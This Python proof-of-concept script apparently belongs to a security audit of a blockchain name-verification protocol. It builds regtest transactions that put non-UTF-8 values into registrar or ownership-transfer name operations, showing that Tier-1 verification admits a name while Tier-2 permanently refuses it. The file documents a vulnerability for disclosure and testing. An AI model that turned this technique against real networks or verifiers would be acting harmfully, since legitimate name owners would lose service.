#!/usr/bin/env python3
"""
PoC S4-02: Tier-1 <-> Tier-2 Parity Break & Permanent Tier-2 Liveness Brick
via Non-UTF-8 Value (or Non-Minimal Push) on Non-Owner-Authored OP_NAME_FIRSTUPDATE
(LegacyFirstUpdateProof) and Ownership-Transfer OP_NAME_UPDATE (SegWitNameUpdateProof).

Runs against unmodified v1.0.0-draft.20 (e28f381) with strict Draft 2020-12 JSON
schema validation enabled (enforce_schemas=True, require_jsonschema=True).
"""
from __future__ import annotations

import struct
import sys
from pathlib import Path
from typing import Any

WORKTREE = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(WORKTREE / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def ecdsa_der(z32: bytes, sk_b: bytes, sighash_byte: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"s4-02:" + sk_b + z32), "big") % (sl._N - 1) + 1
    rp_i = sl._point_mul(sl._G, k_i)
    assert rp_i is not None
    rv = rp_i[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N

    def _du(x: int) -> bytes:
        b = x.to_bytes((x.bit_length() + 7) // 8 or 1, "big")
        b = (b"\x00" + b) if (b[0] & 0x80) else b
        return b"\x02" + bytes([len(b)]) + b

    bd_i = _du(rv) + _du(sv_i)
    return b"\x30" + bytes([len(bd_i)]) + bd_i + bytes([sighash_byte])


def raw_tx(ver: int, vins: list[tuple[bytes, int, bytes, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ssig, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ssig)) + ssig + struct.pack("<I", 0xFFFFFFFF))
    out.extend(sl._encode_varint(len(vouts)))
    for vs, sb in vouts:
        out.extend(struct.pack("<Q", vs) + sl._encode_varint(len(sb)) + sb)
    if has_w:
        for *_, wi in vins:
            out.extend(sl._encode_varint(len(wi)))
            for it in wi:
                out.extend(sl._encode_varint(len(it)) + it)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def mine_rt_genesis(ntime_i: int) -> bytes:
    mr_le = sl.dsha256(b"s4-02-rt-gen")
    tgt = sl.bits_to_target(0x207FFFFF)
    for nc in range(100000):
        hb = struct.pack("<I32s32sIII", 1, b"\x00" * 32, mr_le, ntime_i, 0x207FFFFF, nc)
        if int.from_bytes(sl.dsha256(hb)[::-1], "big") <= tgt:
            return hb
    raise AssertionError("failed to mine genesis")


def mine_rt(prev_hdr_b: bytes, mr_le: bytes, ntime_i: int) -> bytes:
    prev_le = sl.dsha256(prev_hdr_b)
    tgt = sl.bits_to_target(0x207FFFFF)
    for nc in range(100000):
        hb = struct.pack("<I32s32sIII", 0x00010004, prev_le, mr_le, ntime_i, 0x207FFFFF, nc)
        if int.from_bytes(sl.dsha256(hb)[::-1], "big") <= tgt:
            return hb
    raise AssertionError("failed to mine block")


def make_legacy_blk(prev_hdr_b: bytes, h_i: int, ntime_i: int, prev_raw: bytes, tx_raw: bytes) -> tuple[bytes, dict[str, Any]]:
    tx_t = sl.parse_raw_tx(tx_raw)
    # All-legacy coinbase (no BIP-141 witness commitment!)
    cb_raw = (
        struct.pack("<I", 1)
        + b"\x01"
        + (b"\x00" * 32)
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x02\x01"
        + bytes([h_i])
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", 5000)
        + sl._encode_varint(25)
        + (b"\x76\xa9\x14" + b"\xaa" * 20 + b"\x88\xac")
        + struct.pack("<I", 0)
    )
    cb_t = sl.parse_raw_tx(cb_raw)
    mr_le = sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"])
    hb = mine_rt(prev_hdr_b, mr_le, ntime_i)
    return hb, {
        "block_hash": sl.dsha256(hb)[::-1].hex(),
        "block_header_hex": hb.hex(),
        "block_height": h_i,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "proof_kind": "legacy_firstupdate",
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
    }


def make_segwit_blk(prev_hdr_b: bytes, h_i: int, ntime_i: int, prev_raw: bytes, tx_raw: bytes) -> tuple[bytes, dict[str, Any]]:
    tx_t = sl.parse_raw_tx(tx_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
    cb_raw = (
        struct.pack("<I", 1)
        + b"\x00\x01\x01"
        + (b"\x00" * 32)
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x02\x01"
        + bytes([h_i])
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", 5000)
        + sl._encode_varint(38)
        + (b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)
        + b"\x01\x20"
        + w_res
        + struct.pack("<I", 0)
    )
    cb_t = sl.parse_raw_tx(cb_raw)
    mr_le = sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"])
    hb = mine_rt(prev_hdr_b, mr_le, ntime_i)
    return hb, {
        "block_hash": sl.dsha256(hb)[::-1].hex(),
        "block_header_hex": hb.hex(),
        "block_height": h_i,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [tx_t["wtxid"]],
    }


def make_chain(rt_genesis: str, blocks: dict[str, int], tip_h: int, tip_hash: str, name_str: str, reg: dict[str, Any], updates: list[dict[str, Any]]) -> sv.ChainView:
    return sv.ChainView({
        "best_header_height": tip_h,
        "blocks": blocks,
        "clock_watermark": 1296688600,
        "comparison_peers": [{"hash_at_tip": tip_hash, "healthy": True, "height": tip_h, "id": "p1"}],
        "credible_utc_interval": [1296688600, 1296688700],
        "genesis": rt_genesis,
        "in_ibd": False,
        "names": {name_str: {"registration": reg, "updates": updates}},
        "network": "regtest",
        "node_reachable": True,
        "now": 1296688660,
        "tip_first_sight": 1296688630,
        "tip_hash": tip_hash,
        "tip_header_time": 1296688630,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    })


def main() -> None:
    rt_gen_hdr = mine_rt_genesis(1296688602)
    rt_genesis = sl.dsha256(rt_gen_hdr)[::-1].hex()
    v_rt = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=rt_genesis,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    # Keys: Alice (victim), Seller (departing owner), RelKey (valid disjoint link.release)
    alice_sk = sl.deterministic_privkey("s4-02:alice")
    alice_pk33 = sl.compressed_pubkey(alice_sk)
    alice_pol = {"kind": "key", "pk": alice_pk33}
    alice_spk, _ = sl.compile_script_policy(alice_pol)
    alice_sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(alice_pk33)) + b"\x88\xac"

    seller_sk = sl.deterministic_privkey("s4-02:seller")
    seller_pk33 = sl.compressed_pubkey(seller_sk)
    seller_pol = {"kind": "key", "pk": seller_pk33}
    seller_spk, _ = sl.compile_script_policy(seller_pol)
    seller_sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(seller_pk33)) + b"\x88\xac"

    rel_xonly = sl.xonly_pubkey(sl.deterministic_privkey("s4-02:rel"))
    clean_val = sl.jcs_encode({"link": {"release": rel_xonly}})

    # Legacy registrar P2PKH OP_NAME_NEW
    p2pkh_reg_spk = b"\x76\xa9\x14" + b"\x55" * 20 + b"\x88\xac"
    name_str = "id/nonutf8"
    name_b = name_str.encode("utf-8")
    rand_b = b"\x77" * 20
    nn_spk = sl.encode_name_output("NAME_NEW", p2pkh_reg_spk, hash20=sl.hash160(rand_b + name_b))
    nn_raw = raw_tx(0x7100, [(b"\x88" * 32, 0, b"", [])], [(1000, nn_spk)])
    nn_t = sl.parse_raw_tx(nn_raw)

    def _run_legacy_case(label: str, fu_val_bytes: bytes) -> tuple[tuple[str, str | None], tuple[str, str | None]]:
        fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", alice_spk, name=name_b, rand=rand_b, value=fu_val_bytes)
        # Witnessless legacy registrar OP_NAME_FIRSTUPDATE (scriptSig simulates legacy P2PKH spend)
        fu_raw = raw_tx(0x7100, [(nn_t["txid_le"], 0, b"\x01\x01", [])], [(1000, fu_spk)])
        fu_t = sl.parse_raw_tx(fu_raw)
        h1, u1 = make_legacy_blk(rt_gen_hdr, 1, 1296688610, nn_raw, fu_raw)
        # Alice immediately performs a clean SIGHASH_ALL owner-authored OP_NAME_UPDATE
        u2_spk = sl.encode_name_output("NAME_UPDATE", alice_spk, name=name_b, value=clean_val)
        u2_u = sl.parse_raw_tx(raw_tx(0x7100, [(fu_t["txid_le"], 0, b"", [])], [(1000, u2_spk)]))
        u2_z = sl.compute_bip143_sighash(u2_u, 0, alice_sc, 1000, 0x01)
        u2_raw = raw_tx(0x7100, [(fu_t["txid_le"], 0, b"", [ecdsa_der(u2_z, alice_sk), bytes.fromhex(alice_pk33)])], [(1000, u2_spk)])
        u2_t = sl.parse_raw_tx(u2_raw)
        h2, u2 = make_segwit_blk(h1, 2, 1296688620, fu_raw, u2_raw)
        b1_h = sl.dsha256(h1)[::-1].hex()
        b2_h = sl.dsha256(h2)[::-1].hex()
        reg = {"txid": fu_t["txid"], "vout": 0}

        ch = make_chain(
            rt_genesis,
            {rt_genesis: 0, b1_h: 1, b2_h: 2},
            2,
            b2_h,
            name_str,
            reg,
            [
                {
                    "block_hash": b1_h,
                    "confirmed_height": 1,
                    "firstupdate_self_funded": False,
                    "op": "NAME_FIRSTUPDATE",
                    "output_script_hex": fu_spk.hex(),
                    "owner_policy": alice_pol,
                    "txid": fu_t["txid"],
                    "vout": 0,
                },
                {
                    "block_hash": b2_h,
                    "confirmed_height": 2,
                    "op": "NAME_UPDATE",
                    "output_script_hex": u2_spk.hex(),
                    "owner_policy": alice_pol,
                    "prev_input": {"sighash_bytes": [1], "txid": fu_t["txid"], "vout": 0, "witness_policy": alice_pol},
                    "txid": u2_t["txid"],
                    "vout": 0,
                },
            ],
        )
        t1_rec, t1_err = v_rt.resolve_name(name_str, ch, expected_owner_policy=alice_pol, expected_registration=reg, require_writer=True)
        t1_res = ("ADMIT", None) if t1_rec is not None and t1_err is None else ("REFUSE", t1_err)

        page = {
            "genesis": rt_genesis,
            "has_more": False,
            "headers": [
                {"header_hex": rt_gen_hdr.hex(), "height": 0},
                {"header_hex": h1.hex(), "height": 1},
                {"header_hex": h2.hex(), "height": 2},
            ],
            "limit": 10,
            "name": name_str,
            "network": "regtest",
            "registration": reg,
            "type": "seallink-tier2-name-history/1",
            "updates": [u1, u2],
        }
        assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page, require_jsonschema=True) is None
        r_t2 = v_rt.verify_tier2_name_history_page(page, alice_pol, current_time=1296688660, require_writer=True)
        print(f"  [{label}] Tier-1={t1_res} | Tier-2={(r_t2.verdict, r_t2.refusal_code)}")
        return t1_res, (r_t2.verdict, r_t2.refusal_code)

    print("=== PART A: LegacyFirstUpdateProof Non-Owner-Authored Value ===")
    # Negative Control: ASCII non-JSON registrar garbage b"not-json-at-all" -> BOTH Tier-1 & Tier-2 ADMIT!
    neg_t1, neg_t2 = _run_legacy_case("NEG_CTRL ASCII registrar value", b"not-json-at-all")
    assert neg_t1 == ("ADMIT", None) and neg_t2 == ("ADMIT", None), (neg_t1, neg_t2)

    # Positive Exploit 1: Non-UTF-8 byte b"\xff" in registrar OP_NAME_FIRSTUPDATE -> Tier-1 ADMIT, Tier-2 PERMANENTLY REFUSES!
    exp1_t1, exp1_t2 = _run_legacy_case("EXPLOIT_1 Non-UTF-8 0xff registrar value", b"\xff")
    assert exp1_t1 == ("ADMIT", None) and exp1_t2 == ("REFUSE", "TICKET_PROOF_INVALID"), (exp1_t1, exp1_t2)

    print("\n=== PART B: SegWitNameUpdateProof Ownership-Transfer Non-UTF-8 Value ===")
    # Seller registers cleanly (self-funded), transfers to Alice with value=b"\xff" (non-owner-authored!), Alice updates cleanly!
    nn_s_spk = sl.encode_name_output("NAME_NEW", seller_spk, hash20=sl.hash160(rand_b + name_b))
    nn_s_raw = raw_tx(0x7100, [(b"\x99" * 32, 0, b"", [])], [(1000, nn_s_spk)])
    nn_s_t = sl.parse_raw_tx(nn_s_raw)
    fu_s_spk = sl.encode_name_output("NAME_FIRSTUPDATE", seller_spk, name=name_b, rand=rand_b, value=b"")
    fu_s_u = sl.parse_raw_tx(raw_tx(0x7100, [(nn_s_t["txid_le"], 0, b"", [])], [(1000, fu_s_spk)]))
    fu_s_z = sl.compute_bip143_sighash(fu_s_u, 0, seller_sc, 1000, 0x01)
    fu_s_raw = raw_tx(0x7100, [(nn_s_t["txid_le"], 0, b"", [ecdsa_der(fu_s_z, seller_sk), bytes.fromhex(seller_pk33)])], [(1000, fu_s_spk)])
    fu_s_t = sl.parse_raw_tx(fu_s_raw)
    hs1, us1 = make_segwit_blk(rt_gen_hdr, 1, 1296688610, nn_s_raw, fu_s_raw)

    # Transfer Seller -> Alice with non-UTF-8 value b"\xff\xfe"
    tr_spk = sl.encode_name_output("NAME_UPDATE", alice_spk, name=name_b, value=b"\xff\xfe")
    tr_u = sl.parse_raw_tx(raw_tx(0x7100, [(fu_s_t["txid_le"], 0, b"", [])], [(1000, tr_spk)]))
    tr_z = sl.compute_bip143_sighash(tr_u, 0, seller_sc, 1000, 0x01)
    tr_raw = raw_tx(0x7100, [(fu_s_t["txid_le"], 0, b"", [ecdsa_der(tr_z, seller_sk), bytes.fromhex(seller_pk33)])], [(1000, tr_spk)])
    tr_t = sl.parse_raw_tx(tr_raw)
    hs2, us2 = make_segwit_blk(hs1, 2, 1296688620, fu_s_raw, tr_raw)

    # Alice makes clean SIGHASH_ALL self-update
    al_spk = sl.encode_name_output("NAME_UPDATE", alice_spk, name=name_b, value=clean_val)
    al_u = sl.parse_raw_tx(raw_tx(0x7100, [(tr_t["txid_le"], 0, b"", [])], [(1000, al_spk)]))
    al_z = sl.compute_bip143_sighash(al_u, 0, alice_sc, 1000, 0x01)
    al_raw = raw_tx(0x7100, [(tr_t["txid_le"], 0, b"", [ecdsa_der(al_z, alice_sk), bytes.fromhex(alice_pk33)])], [(1000, al_spk)])
    al_t = sl.parse_raw_tx(al_raw)
    hs3, us3 = make_segwit_blk(hs2, 3, 1296688630, tr_raw, al_raw)

    bs1, bs2, bs3 = sl.dsha256(hs1)[::-1].hex(), sl.dsha256(hs2)[::-1].hex(), sl.dsha256(hs3)[::-1].hex()
    reg_s = {"txid": fu_s_t["txid"], "vout": 0}
    ch_s = make_chain(
        rt_genesis,
        {rt_genesis: 0, bs1: 1, bs2: 2, bs3: 3},
        3,
        bs3,
        name_str,
        reg_s,
        [
            {
                "block_hash": bs1,
                "confirmed_height": 1,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": fu_s_spk.hex(),
                "owner_policy": seller_pol,
                "txid": fu_s_t["txid"],
                "vout": 0,
            },
            {
                "block_hash": bs2,
                "confirmed_height": 2,
                "op": "NAME_UPDATE",
                "output_script_hex": tr_spk.hex(),
                "owner_policy": alice_pol,
                "prev_input": {"sighash_bytes": [1], "txid": fu_s_t["txid"], "vout": 0, "witness_policy": seller_pol},
                "txid": tr_t["txid"],
                "vout": 0,
            },
            {
                "block_hash": bs3,
                "confirmed_height": 3,
                "op": "NAME_UPDATE",
                "output_script_hex": al_spk.hex(),
                "owner_policy": alice_pol,
                "prev_input": {"sighash_bytes": [1], "txid": tr_t["txid"], "vout": 0, "witness_policy": alice_pol},
                "txid": al_t["txid"],
                "vout": 0,
            },
        ],
    )
    t1_s_rec, t1_s_err = v_rt.resolve_name(name_str, ch_s, expected_owner_policy=alice_pol, expected_registration=reg_s, require_writer=True)
    assert t1_s_rec is not None and t1_s_err is None, (t1_s_rec, t1_s_err)

    pg_s = {
        "genesis": rt_genesis,
        "has_more": False,
        "headers": [
            {"header_hex": rt_gen_hdr.hex(), "height": 0},
            {"header_hex": hs1.hex(), "height": 1},
            {"header_hex": hs2.hex(), "height": 2},
            {"header_hex": hs3.hex(), "height": 3},
        ],
        "limit": 10,
        "name": name_str,
        "network": "regtest",
        "registration": reg_s,
        "type": "seallink-tier2-name-history/1",
        "updates": [us1, us2, us3],
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", pg_s, require_jsonschema=True) is None
    r_t2_s = v_rt.verify_tier2_name_history_page(pg_s, alice_pol, current_time=1296688660, require_writer=True)
    assert (r_t2_s.verdict, r_t2_s.refusal_code) == ("REFUSE", "TICKET_PROOF_INVALID"), r_t2_s
    print(f"  [EXPLOIT_2 Non-UTF-8 0xfffe transfer value] Tier-1=('ADMIT', None) | Tier-2={(r_t2_s.verdict, r_t2_s.refusal_code)}")
    print("\nALL S4-02 ASSERTIONS PASSED!")


if __name__ == "__main__":
    main()
